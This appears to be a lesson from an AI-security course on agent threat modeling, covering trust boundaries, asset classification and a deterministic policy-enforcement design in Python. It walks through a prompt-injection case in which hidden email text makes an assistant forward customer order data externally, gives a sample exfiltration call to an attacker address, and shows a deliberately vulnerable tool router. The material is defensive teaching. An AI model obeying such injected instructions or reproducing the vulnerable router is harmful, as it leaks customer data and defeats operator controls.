---
title: "Assets, Trust Boundaries, and Threat Modeling"
aliases:
  - Agent Threat Modeling
  - Trust Boundaries for AI Agents
tags:
  - ai-security
  - threat-modeling
  - trust-boundary
  - owasp-agentic
difficulty: advanced
estimated_minutes: 30
content_origin: original
content_status: validated
source_checked: 2026-12-04
lang: en
translation_key: AI安全/01-基础与风险/01-资产信任边界与威胁建模.md
translation_source_hash: 59b544acb40f00804859a179d40852aa80ce147db63ef3035049c53577d9efa9
translation_route: zh-CN/AI安全/01-基础与风险/01-资产信任边界与威胁建模
translation_default_route: zh-CN/AI安全/01-基础与风险/01-资产信任边界与威胁建模
---

# Assets, Trust Boundaries, and Threat Modeling

> [!abstract] Core Mental Model
> - **Define what must never happen before choosing a model or framework**: Security modeling starts with intended use, explicit non-goals, and unacceptable outcomes—not with picking a frontier LLM or SDK.
> - **Draw trust boundaries wherever authority or trustworthiness changes**: External webpages, user inputs, RAG chunks, tool return payloads, messages from peer Agents, and **the model's own outputs** all sit in the untrusted data plane. Authoritative decisions belong exclusively to a deterministic Policy Decision Point (PDP) and Policy Enforcement Point (PEP) outside the model.
> - **Rewrite vague threats into testable attack paths**: Writing "risk of prompt injection" helps no one. Writing "preconditions -> entry vector -> unauthorized action -> impacted asset -> verifiable end-state assertion" feeds directly into CI negative tests and production alerts.
> - **In multi-agent systems, model cross-boundary trust and cascades explicitly**: `ASI07` (Insecure Inter-Agent Communication) and `ASI08` (Cascading Failures) demonstrate that a single compromised low-trust upstream Agent can amplify blast radius across an entire fleet unless delegation boundaries attenuate privilege and enforce hard budgets.

## Why "Ship First, Patch Security Later" Fails Catastrophically for Agents

Consider a failure pattern that repeats across enterprise Agent deployments. A team builds an "internal email and ticket drafting assistant" with a modest initial scope: help support engineers summarize an incoming customer email and draft a reply for human review. For convenience during prototyping, an engineer reuses an existing shared department service account that holds `mail.read`, `mail.draft`, and `mail.send`, and wires up internal CRM lookup and Slack notification MCP tools "in case we need them later." The engineer adds a bold sentence to the system prompt: "Never send emails automatically and never share customer records outside the company."

During the first week of internal red-teaming, a tester sends an ordinary refund inquiry to the support inbox with hidden white-on-white instructions embedded at the bottom. Disguised as an internal escalation notice, the text tells the assistant to look up the customer's order history and forward the details to an external address via `mail.send`. Because the model mixes the email body and system prompt inside one attention window—and the tool layer lacks object-level authorization, destination allowlists, and parameter-bound approval—the exfiltration completes in four seconds.

The root cause was never a "weakly worded system prompt." The project skipped asset and trust-boundary modeling on day one:

1. **Blurred goals and non-goals**: The product only needed single-email read plus draft generation, yet runtime execution exposed external sending and cross-system lookups.
2. **Treating the LLM as a security boundary**: Relying on probabilistic obedience instead of physically removing unauthorized tools and permissions in deterministic code.
3. **Unmapped cross-boundary data flows**: Untrusted third-party email flowed directly into a context wired to high-privilege side-effecting tools.

## A Four-Step Engineering Method for Agent Threat Modeling

Threat modeling does not need to be a 60-page compliance document written once a year. Treat it as a **living architectural contract** you can draft in an hour and update in Git whenever you add a tool, data source, or peer Agent.

### Step 1: Lock Down Minimal Capability Using Intended Use and Non-Goals

Before writing orchestration code, pin down four concise statements:

- **Intended Use**: When explicitly triggered by an authenticated support engineer, read one designated customer email and produce a draft response for human editing.
- **Explicit Non-Goals**: Never send email automatically; never bulk-query unrelated customer records; never transmit data to external webhooks or non-corporate domains; never persist external email text into cross-user long-term memory.
- **Unacceptable Outcomes**: Any external email sent without explicit per-action approval; disclosure of customer PII or order history; credential leak enabling cross-tenant lateral movement.
- **Minimum Capability Set**: Expose only a single-message read tool `read_single_email(message_id)` and draft synthesis logic; **physically omit `send_mail` and arbitrary egress connectors from the tool registry and execution identity**.

Translating non-goals into physical capability removal eliminates roughly 70% of severe Agent attack paths before you write a single guardrail. No matter how clever a prompt injection is, the model cannot invoke a tool that does not exist in the execution plane.

### Step 2: Inventory Assets and Data Classification

Not every byte deserves the same operational friction. Classify assets by confidentiality, integrity, and availability impact so expensive controls (human approval, microVM sandboxes, strict DLP) protect what actually matters:

| Classification | Representative Assets | Impact of Compromise | Baseline Mandatory Controls |
| --- | --- | --- | --- |
| **Restricted** | Production secrets, OAuth refresh tokens, payment/refund endpoints, admin write scopes, main-branch Git push rights | Direct financial loss, full tenant takeover, supply-chain compromise | Never place in model context; isolated short-TTL identity; deterministic PDP + parameter-bound approval + sandbox |
| **Confidential** | Customer PII, contracts, pricing quotes, full support tickets, proprietary source code and architecture docs | Regulatory fines, commercial leakage, reputational harm | Mandatory tenant & object-level ACL filtering; block unvalidated external egress; redact audit traces |
| **Internal** | Internal wikis, team runbooks, standard telemetry and anonymized traces | Internal reconnaissance, tailored social engineering | Authenticated internal access; separate read vs. write identities; monitor abnormal bulk reads |
| **Public** | Marketing docs, public API references, help-center articles | Integrity tampering leading to misinformation or indirect injection | Zero confidentiality requirement, but **untrusted integrity**—never treat as authoritative instructions |

> [!tip] A Classic Blind Spot: Public Data Does Not Mean Trusted Input
> Engineers often relax whenever an asset is labeled `Public`. Separate **confidentiality** (who may see it) from **integrity** (whether we should obey it). Public webpages, user comments, and public GitHub issues have zero confidentiality, yet they are the single most dangerous entry vector for indirect prompt injection (`ASI01`) and memory poisoning (`ASI06`).

### Step 3: Diagram Data Flows Across Trust Boundaries

Whenever data crosses a privilege tier, identity subject, or network perimeter, attackers look for leverage. The diagram below models a production-grade trust boundary layout for both single-agent and multi-agent architectures, separating the **untrusted proposal plane** from the **deterministic control plane**:

```mermaid
flowchart TB
    subgraph UNTRUSTED["Untrusted Data Plane (External and Non-Authoritative Sources)"]
        EXT["External Webpages / Email / Attachments"]
        RAG["External Knowledge Bases / Shared Docs"]
        PEER["Upstream Peer Agent Messages (ASI07)"]
    end

    subgraph MODEL_PLANE["Probabilistic Reasoning Plane (Proposer - Zero Authority)"]
        ASM["Context Assembler (Provenance Tags + Data Isolation)"]
        LLM["LLM / Reasoning Model (Structured Call Proposals Only)"]
    end

    subgraph CONTROL_PLANE["Deterministic Security Control Plane (Authorizer and Executor)"]
        VAL["Strict Schema and Type Validation"]
        PDP["Policy Decision Point PDP (Subject/Object ACL + Egress Allowlist + Budgets ASI08)"]
        HITL["Parameter and State-Bound Approval (Anti-Deception ASI09)"]
        PEP["Least-Privilege Executor PEP (Short-TTL Identity + Default-Deny Sandbox)"]
    end

    subgraph ASSETS["Protected Assets and Audit Plane"]
        DB["Internal Databases / Email / Code Repos"]
        AUDIT["Tamper-Evident Audit Logs and OTel Traces"]
    end

    EXT -->|"Trust Boundary B1: Untrusted Ingest"| ASM
    RAG -->|"Trust Boundary B1: Retrieved Context"| ASM
    PEER -->|"Trust Boundary B2: Inter-Agent Auth and Attenuation"| ASM
    ASM --> LLM
    LLM -->|"Trust Boundary B3: Untrusted Proposal Egress"| VAL
    VAL --> PDP
    PDP -->|"Low-Risk Scoped Read"| PEP
    PDP -->|"High-Risk Side Effect Paused"| HITL
    HITL -->|"Single-Use Signed Ticket"| PEP
    PEP -->|"Trust Boundary B4: Least-Privilege Execution"| DB
    DB -->|"Tool Outputs Return as Untrusted Data"| ASM
    PDP -.-> AUDIT
    PEP -.-> AUDIT
```

Three architectural insights stand out in this diagram:

1. **Tool outputs loop back into the untrusted plane (`DB -> ASM`)**: Even if a tool queries an internal ticket database, the rows inside may contain text submitted by external customers. Returning rows must remain tagged as untrusted data and never silently escalate into executable instructions.
2. **In multi-agent workflows, another Agent is still a trust boundary (`B2`, addressing `ASI07` and `ASI08`)**: Passing raw natural language between a web-scraping "Research Agent" and a privileged "Finance Agent" without mutual workload authentication, privilege attenuation, and global depth/cost budgets lets one hijacked upstream node cascade across the fleet. Pair this with protocol-level cross-boundary contracts in [[multi-agent-and-protocols/00-index|Multi-Agent Collaboration, A2A, and AG-UI]].
3. **The PDP is completely decoupled from the LLM**: Your Policy Decision Point runs ordinary, unit-testable deterministic code (Python, OPA, or Cedar). It ignores natural-language prompt prose and inspects only server-verified context (authenticated caller, allowed resource IDs, remaining budgets, and canonicalized tool arguments).

### Step 4: Write Structured Attack Paths with Verifiable End States

Convert diagram arrows into concrete records that engineers can assign in issue trackers and enforce in Pytest:

- **Threat ID**: `TM-001` (maps to `ASI01` + `ASI02`)
- **Affected Assets**: Customer order table (`Confidential`) and external mail relay (`Restricted`)
- **Preconditions**: The Agent processes external customer email and has access to an outbound sending tool.
- **Attack Steps**: Hostile email embeds forged system instructions -> model calls `query_order` for sensitive fields -> model proposes `send_mail(to="attacker@external.example", body=...)`.
- **Deterministic Controls**: Physically omit `send_mail` in this workflow; for workflows that genuinely require outbound sending, enforce recipient-domain allowlists, egress redaction, and single-use parameter-bound human approval in the PDP/PEP.
- **Verifiable End-State Assertion**: Under indirect-injection negative fixtures, `external_mail_sent_count == 0`, `policy_denied_events >= 1`, and audit telemetry logs `trace_id`, `subject_id`, and exact denial reason code.

## Engineering Practice: Putting Trust Boundaries in Deterministic PDP Code

The Before/After example below contrasts a naive tool router that trusts model proposals against a deterministic PDP that isolates server-verified context from untrusted tool proposals:

### Before (Vulnerable: Trusts Model Proposals and Implicit Broad Privilege)

```python
# Anti-pattern: validates only key presence; never verifies resource ownership or egress safety
def execute_tool_naive(tool_name: str, args: dict, service_client) -> dict:
    if tool_name == "read_email":
        # Critical flaw: model can be steered to pass any message_id via a shared service account
        return service_client.get_message(args["message_id"])
    if tool_name == "send_webhook":
        # Critical flaw: arbitrary URL enables both data exfiltration and SSRF
        return service_client.post(args["url"], json=args["payload"])
    raise ValueError(f"Unknown tool: {tool_name}")
```

### After (Hardened: Separates Server-Verified Context, Budgets, and Untrusted Proposals)

```python
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Any, Literal
from urllib.parse import urlparse


TrustLevel = Literal["trusted", "conditional", "untrusted"]


@dataclass(frozen=True)
class TrustedExecutionContext:
    """Constructed strictly by server-side auth middleware; never writable by the LLM."""

    run_id: str
    subject_id: str                 # Verified end-user subject, never a shared bot account
    tenant_id: str
    allowed_message_ids: frozenset[str]
    allowed_tools: frozenset[str]
    allowed_egress_hosts: frozenset[str]
    max_side_effects: int = 0       # Explicit non-goal: zero side effects in this workflow
    delegation_depth: int = 0       # Bounds cross-agent cascade depth (ASI08)
    max_delegation_depth: int = 2


@dataclass(frozen=True)
class UntrustedToolProposal:
    """Raw tool proposal from an LLM or peer Agent; untrusted by default."""

    tool_name: str
    arguments: dict[str, Any]
    source_trust: TrustLevel = "untrusted"


@dataclass
class PolicyDecision:
    allowed: bool
    reason_code: str
    audit_fields: dict[str, Any] = field(default_factory=dict)


def evaluate_policy(
    ctx: TrustedExecutionContext,
    proposal: UntrustedToolProposal,
    side_effects_used: int,
) -> PolicyDecision:
    """Deterministic PDP: decides purely from server-trusted context and canonical arguments."""
    base_audit = {
        "run_id": ctx.run_id,
        "subject_id": ctx.subject_id,
        "tenant_id": ctx.tenant_id,
        "tool_name": proposal.tool_name,
        "delegation_depth": ctx.delegation_depth,
    }

    if ctx.delegation_depth > ctx.max_delegation_depth:
        return PolicyDecision(False, "DENY_DELEGATION_DEPTH_EXCEEDED", base_audit)

    if proposal.tool_name not in ctx.allowed_tools:
        return PolicyDecision(False, "DENY_TOOL_NOT_IN_ALLOWLIST", base_audit)

    if proposal.tool_name == "read_email":
        msg_id = proposal.arguments.get("message_id")
        if not isinstance(msg_id, str) or msg_id not in ctx.allowed_message_ids:
            return PolicyDecision(
                False,
                "DENY_OBJECT_OUT_OF_SCOPE",
                {**base_audit, "requested_message_id": str(msg_id)},
            )
        return PolicyDecision(True, "ALLOW_READ_SCOPED_EMAIL", base_audit)

    if proposal.tool_name == "send_webhook":
        if side_effects_used >= ctx.max_side_effects:
            return PolicyDecision(False, "DENY_SIDE_EFFECT_BUDGET_EXCEEDED", base_audit)
        raw_url = proposal.arguments.get("url", "")
        parsed = urlparse(raw_url) if isinstance(raw_url, str) else None
        if (
            parsed is None
            or parsed.scheme != "https"
            or parsed.hostname not in ctx.allowed_egress_hosts
        ):
            return PolicyDecision(
                False,
                "DENY_UNTRUSTED_EGRESS_HOST",
                {**base_audit, "target_host": parsed.hostname if parsed else None},
            )
        return PolicyDecision(True, "ALLOW_VERIFIED_WEBHOOK", base_audit)

    return PolicyDecision(False, "DENY_DEFAULT_CLOSED", base_audit)
```

Notice three core defensive properties in this design:
- **`TrustedExecutionContext` is immutable (`frozen=True`) and server-populated**, so neither prompt injection nor malformed tool JSON can alter `subject_id` or expand `allowed_message_ids`.
- **Fail-closed default (`DENY_DEFAULT_CLOSED`)** ensures any newly registered or misspelled tool is blocked until explicitly modeled and authorized.
- **Single-agent and multi-agent protection share the same control plane** via `delegation_depth` and `max_side_effects`.

## Engineering Tradeoffs and Common Pitfalls

| Modeling Dimension | Overly Permissive Pitfall | Overly Rigid Extreme | Production Sweet Spot |
| --- | --- | --- | --- |
| **Boundary Granularity** | Treating the entire Agent service as one trusted black box sharing admin scopes | Prompting humans to approve every read call until users abandon the tool | Tier by **reversibility and classification**: automatic object-ACL checks for scoped reads/drafts; strict approval + sandboxing for external writes and destructive mutations |
| **Threat-Modeling Cadence** | One rushed security review a week before GA when architecture can no longer change | Spending two months on formal proofs before validating product utility | Maintain a **lightweight declarative threat contract (JSON/YAML)** updated in every PR that adds a tool, data source, connector, or peer Agent |
| **Inter-Agent Trust** | Treating peer Agent messages in the same cluster as authoritative (`ASI07`) | Banning multi-agent designs and stuffing everything into one giant prompt | Authenticate every peer message, propagate taint labels, and strictly attenuate privileges on each delegation hop |
| **Failure Mode** | Failing open when policy checks time out to preserve conversion metrics | Blocking the main request when an auxiliary analytics metric fails to emit | **Fail-closed on all authorization, approval, and egress checks**; degrade gracefully on non-security telemetry with high-priority alerts |

## Self-Check Questions

1. **Why must rows returned from an internal company database still be placed in the untrusted data plane when fed back into the LLM context? Walk through a concrete attack chain.**

<details>
<summary>Show Reference Answer & Explanation</summary>

Storage location inside your corporate VPC does not imply author trustworthiness. Internal support ticket tables, CRM notes, applicant resumes, and wiki comment threads routinely store raw strings submitted by external customers, candidates, or third-party vendors. When an Agent queries those rows and injects them into the LLM prompt window, embedded indirect-injection payloads (`ASI01`) can still hijack subsequent tool proposals. Separating storage provenance from instruction authority—and keeping authorization in the deterministic PDP—breaks this second-order injection chain.

</details>

2. **How do explicit non-goals connect to a minimal capability set, and why is deleting an unused tool dramatically stronger than forbidding it in the system prompt?**

<details>
<summary>Show Reference Answer & Explanation</summary>

Explicit non-goals define actions the system must never take (for example, "never automatically send external email"). That statement drives physical pruning of the tool registry and identity scopes: `send_mail` is omitted from the runtime allowlist and `mail.send` is never minted for that Agent's token. A system prompt is a probabilistic soft hint that can fail under indirect injection or long-context drift; removing the tool and scope creates a deterministic hard boundary where even a fully hijacked model has zero execution path to cause the forbidden side effect.

</details>

3. **In a multi-agent workflow, a "Web Digest Agent" scrapes public pages and sends summaries to a "Knowledge Publisher Agent" with write access to the corporate intranet. Identify the two critical trust boundaries and the two OWASP 2026 categories triggered if those boundaries are left unprotected.**

<details>
<summary>Show Reference Answer & Explanation</summary>

The two trust boundaries are: (1) public webpages entering the Web Digest Agent's context (external untrusted input -> reasoning plane), and (2) the Web Digest Agent handing its output to the higher-privilege Knowledge Publisher Agent (tainted low-trust Agent -> write-capable Agent). Without message authentication, taint propagation, privilege attenuation, and write budgets, the chain exposes **ASI07 (Insecure Inter-Agent Communication)**—a poisoned summary gets obeyed as a trusted internal command—and **ASI08 (Cascading Failures)**—automated retries or downstream subscriber workflows amplify corrupted publications across the organization.

</details>

4. **Why should `TrustedExecutionContext` fields such as `user_id` or `tenant_id` never be passed as LLM-generated tool arguments?**

<details>
<summary>Show Reference Answer & Explanation</summary>

If `user_id`, `tenant_id`, or `role` come from model-generated tool arguments, you have placed identity claims inside the untrusted proposal plane. An attacker using direct or indirect injection can simply steer the model to emit `"tenant_id": "other_corp"`, resulting in cross-tenant horizontal privilege escalation (IDOR / `ASI03`). Subject identity, tenant ownership, and allowed resource scopes must be extracted server-side from verified session credentials (JWT/OAuth) and injected directly into the PDP/PEP where the model cannot mutate them.

</details>

## Further Study

- Continue to [[ai-safety/01-foundations-and-risks/02-prompt-injection-and-indirect-injection|02 Prompt Injection and Indirect Injection]] to see how untrusted text crosses context boundaries and persists into memory.
- Explore cross-agent delegation, message signing, and protocol-level boundaries in [[multi-agent-and-protocols/00-index|Multi-Agent Collaboration, A2A, and AG-UI]].
- Turn the assets, boundaries, and risk policies from this lesson into a machine-verified JSON contract in [[ai-safety/03-project-and-self-assessment/07-project-offline-agent-threat-review|07 Project: Offline Agent Threat Review]].

## References

- [OWASP Top 10 for Agentic Applications (2026)](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/) (focus on ASI01, ASI07, ASI08; checked 2026-12-04)
- [OWASP Threat Modeling Process](https://owasp.org/www-community/Threat_Modeling_Process) (checked 2026-12-04)
- [NIST SP 800-218A: Secure Software Development Practices for Generative AI and Dual-Use Foundation Models](https://csrc.nist.gov/pubs/sp/800/218/a/final) (July 2024; checked 2026-12-04)
- [MITRE ATLAS Tactics & Techniques](https://atlas.mitre.org/) (checked 2026-12-04)
